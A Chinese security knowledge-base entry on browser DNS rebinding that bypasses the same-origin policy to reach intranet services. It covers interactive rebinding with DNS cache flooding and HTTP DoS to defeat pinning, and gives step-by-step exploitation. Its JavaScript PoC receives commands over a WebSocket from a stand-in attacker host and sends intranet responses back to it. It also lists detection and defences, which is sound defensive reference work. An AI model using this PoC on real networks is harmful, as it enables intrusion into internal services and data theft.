---
id: web-generic-dns-rebinding-sop-bypass-interactive-cache-flood-websocket
title: 浏览器 DNS 重绑定绕过同源策略打内网：短 TTL/多 A 记录先公网后内网解析，交互式重绑定用洪水子域清空浏览器 DNS 缓存后经 WebSocket 下发 XHR 指令，HTTP DoS 可逼浏览器放弃 pinned IP 重解析
type: scenario
domain: web
path: web/generic
technique: dns-rebinding-sop-bypass-interactive-cache-eviction
tags:
- web
- dns
- dns-rebinding
- same-origin-policy
- dns-pinning
- websocket
- xhr
- intranet
- browser
cve: []
severity: medium
confidence: medium
status: verified
created: '2026-12-15'
updated: '2026-12-15'
verification:
  verified_by: V1282
  verified_at: '2026-12-15T03:13:55+08:00'
  notes: 已对照原文全文与 14 个图片核对：多 A 记录/短 TTL/DNS Pinning 差异、交互式重绑定（首次解析→攻击者、二次→内网、n1..n120 泛洪清缓存、WebSocket 下发 XHR 指令、100 秒驻留）、HTTP DoS 逼放弃 pinned IP、主机名授权 auth.<ip>.in-addr.arpa 等均与原文一致；原文为综述无产品版本，affected_versions 留空正确。dedup 其余候选仅 related/new，非重复。
url: /docs/web/generic/web-generic-dns-rebinding-sop-bypass-interactive-cache-flood-websocket/
draft: false
kb_aliases:
- DNS 重绑定
- DNS Rebinding
- DNS rebinding 同源绕过
- 交互式 DNS 重绑定
- Interactive DNS Rebinding
- FireDrill
- DNS Pinning 绕过
- HTTP DoS 绕过 DNS pinning
- 浏览器 DNS 缓存泛洪
- 同源策略绕过打内网
---

## 一句话结论

浏览器同源策略按**域名**判源、而网络连接按 DNS 解析到的 **IP** 建立，两者不一致就是 DNS 重绑定的根：攻击者控制域名和 DNS，让它的解析先指向自己的 Web 服务器（受害者加载攻击者 JS，源记为 `attacker.com`），再改成内网 IP，页面随后对 `attacker.com` 的同源 XHR/WebSocket 实际打到内网服务，从而在受害者浏览器里读写内网系统；交互式重绑定（FireDrill 式）用"第 1 次解析→攻击者、第 2 次→内网"的 DNS 状态机 + JS 泛洪随机子域清浏览器 DNS 缓存 + WebSocket 下发指令，还能用对原 IP 的 HTTP DoS 逼浏览器放弃 pinned 缓存重新解析。

## 原理

- **为什么能绕过 SOP**：同源策略比较 scheme/host/port，DNS 重绑定后页面的源仍是 `http://attacker.com`，JS 发起的请求也发给 `attacker.com`，浏览器认为同源放行；但 `attacker.com` 此刻解析到内网 IP，请求落到内网主机的 80 端口——内网服务收到的 `Host: attacker.com` 若不校验就照常响应，攻击者 JS 通过 XHR 即可读响应、改配置。
- **实现基础**（文中列出的常见做法）：
  1. 同一主机名配置多个 A 记录（1996 年攻击 JVM 的手艺）；
  2. 极短 TTL，让浏览器/TTL 缓存很快重解析到新 IP；
  3. 各浏览器/插件的 DNS Pinning 时间不一致（浏览器在自己设的缓存时间内忽略 TTL、只用缓存 IP，这段窗口里的差异可被利用）；
  4. Flash 的 crossdomain.xml 不严谨（文中未展开）。
- **交互式 DNS 重绑定（FireDrill 样式）**：攻击者同时控制 Web 服务器和 DNS 服务器：
  1. 受害者访问 `attack.com`，DNS 服务器识别这是该主机第一次解析 → 返回攻击者 Web 服务器 IP，页面加载含恶意 JS 的钓鱼页；
  2. JS 再请求 `attack.com`，DNS 服务器识别为第二次解析 → 返回内网 IP；
  3. 障碍是浏览器 DNS 缓存/pinning：JS 遍历请求 `n1.takenoteswith.us` … `n120.takenoteswith.us`（文中示例数）把浏览器 DNS 缓存表里的旧条目挤掉（文中称浏览器缓存条目从 100 涨到 Chrome 26 后的约 1000 条，攻击仍可在 10 秒内完成）；
  4. JS 与攻击者 Web 服务器维持 WebSocket 长连接，接收 JSON 指令（如 `{method:'post', url:'/form/login', args:"name=alice"}`），用 XHR 对内网执行请求；需要下载二进制时加 content-type 便于解析，压缩文件在 JS 侧解压并改 content-length，回传数据 base64 放进 JSON；
  5. 为让用户不关标签页，用"下载倒计时 100 秒"之类诱饵页面使其驻留（驻留 = 保持 XSS 页面存活）。
- **绕过 DNS Pinning 的两种方式**：
  - **HTTP DoS**：浏览器二次请求默认用缓存 IP；只要让目标主机拒绝新连接，浏览器会放弃缓存数据重新发起 DNS 解析，拿到重绑定后的内网 IP；
  - **缓存表泛洪** + 交互式重绑定（上一条的 n1..n120 清缓存）。
- **影响**：绕过防火墙/内网隔离，直接访问只在内网可达的服务（路由器管理界面、内部 Web 应用、云元数据类 HTTP 服务等）并读取响应、提交请求（可称"IP 劫持"式内网探测）。

## 触发条件

- 攻击者控制一个域名及其权威 DNS（可编程、能按查询次序/时间返回不同 A 记录），并有攻击者 Web 服务器。
- 受害者浏览器打开攻击者页面（或被诱导打开），且浏览器在攻击窗口内会重新解析该域名（TTL 很小 / pinning 到期 / 缓存被泛洪挤出 / 被 HTTP DoS 逼着重解析）。
- 内网目标服务不校验 `Host`/`Origin` 头，或接受任意主机名（多数家用路由器管理面、内部 API 常见）；且浏览器到该内网 IP 网络可达。

## 利用步骤

1. 配置 `attack.com` 的权威 DNS 为可编程（按计数器应答）：首次查询返回攻击者 Web 服务器 IP，后续查询返回目标内网 IP（如 `192.168.1.1`）；TTL 设很小或 0。
2. 受害者访问 `http://attack.com`，页面加载攻击者 JS（此时源 = `attack.com`）。
3. JS 泛洪随机子域（`n1.attacker-filler-domain.us` … `n120...`）清 DNS 缓存、或等到 pinning 过期；必要时对最初那个 IP 做应用层 DoS 让浏览器放弃缓存重解析。
4. JS 再次请求 `http://attack.com`（同源 XHR/`fetch`/WebSocket），实际打到内网 IP 的服务，通过 WebSocket 从攻击者服务器接收 `{method,url,args}` 指令批量做读/写；结果 base64 经 WS 回传。
5. 用倒计时下载页等诱饵让受害者停留以维持会话；内网服务响应可被读回后继续探测更多内网端口/接口。

## PoC

原文未给完整可执行代码；最小化形态示意：

```javascript
// 受害页 JS（源 = attack.com）
for (let i = 1; i <= 120; i++) {
  let img = new Image();
  img.src = `http://n${i}.attacker-filler.us/`;      // 泛洪清 DNS 缓存
}
const ws = new WebSocket('ws://attacker-shell.example/');   // 接收指令通道
ws.onmessage = (e) => {
  const {method, url, args} = JSON.parse(e.data);
  const xhr = new XMLHttpRequest();
  xhr.open(method, 'http://attack.com' + url, true);   // 同源，实际打向重绑定后的内网 IP
  xhr.onload = () => ws.send(btoa(xhr.responseText));
  xhr.send(args);
};
```

DNS 状态机（伪代码）：

```
query attack.com #1 -> 7.7.7.7        (attacker web server)
query attack.com #2 -> 192.168.1.1    (内网目标)
```

## 变体与关联

- **库内同类**：[[web-generic-ssrf-dns-rebinding-double-resolution-bypass]]（服务端 SSRF 校验与请求两次解析之间的重绑定竞争）、[[web-generic-cors-mlflow-dns-rebinding-missing-host-validation]]（DNS rebinding 打缺 Host/Origin 校验的本地服务）、[[ai-security-mcp-security-ida-pro-mcp-dns-rebinding-py-eval-rce]]、[[ai-security-mcp-security-oauth-authz-server-missing-host-check-rebinding]]、[[mobile-android-app-stale-api-domain-hosts-rebind-capture]]。本条是浏览器侧经典/交互式 DNS 重绑定攻击本身。
- **DNS-based 主机名授权（防御时可选）**：发布 `auth.<reversed-ip>.in-addr.arpa` 与 `www.example.com.auth.<reversed-ip>.in-addr.arpa` 的 A 记录（如 `auth.146.78.64.171.in-addr.arpa IN A 171.64.78.146`），客户端先查 `auth.ip.in-addr.arpa` 确认 IP 在白名单，再查 `域名.auth.[ip].in-addr.arpa` 是否可解析以确认该主机名被授权；或交给可信策略提供商（文中另一条"主机名授权"防线）。
- **其他防护（原文列）**：
  - 防火墙层：封企业对外 53 端口（只允许经本地 DNS 解析外域）、PC 上 dnswall、Windows 防火墙阻断对 127 回环的回环 DNS；
  - 插件：Flash 严格 policy 且 socket 前先检查；Java 用 CONNECT、LiveConnect 与浏览器统一缓存池；
  - 浏览器：JS 不能自定义 `Host`（forbidden header list 含 Host/Origin/Referer 等），所以检查 `Host` 头能否挡住同 IP 多域名；源信息细粒化（比对公钥等目标额外信息）；智能化 pinning（"C 类固定"只允许重绑定同 C 类地址；RFC1938 规定阻止公网/私用 IP 间重绑定）；基于协议的 pinning（crossdomain.xml、反向 DNS 策略）；浏览器与插件共享 pin 数据库、缓存同时存 URL 和 IP，避免 `document.domain=document.domain` 引发的篡改；对交互式重绑定：浏览器检测 Host 是否匹配、增大缓存（不根治）、智能清洗缓存先清无效条目。

## 检测与防御

- **内网服务侧（最有效）**：严格校验 `Host` 头（只接受预期主机名/域名），对 `Host` 非本机预期名的请求拒绝——可阻断这类攻击；监听地址绑定内网并做来源 ACL。
- **浏览器/终端**：启用 DNS pinning、公网与私网地址间禁止重绑定（RFC1938）、共享 pin 缓存、拦截外部域名解析到私网 IP（DNS rebinding protection）；限制外网 DNS 出网（只允许内网 DNS）。
- **检测**：同一域名在短时间内 DNS 应答在公网 IP ↔ 内网 IP 间切换；页面短时间内产生大量随机子域解析（如 `n1..n120` 固定模式，缓存泛洪特征）；内网 Web 服务日志里出现 `Host` 为外部域名的请求。
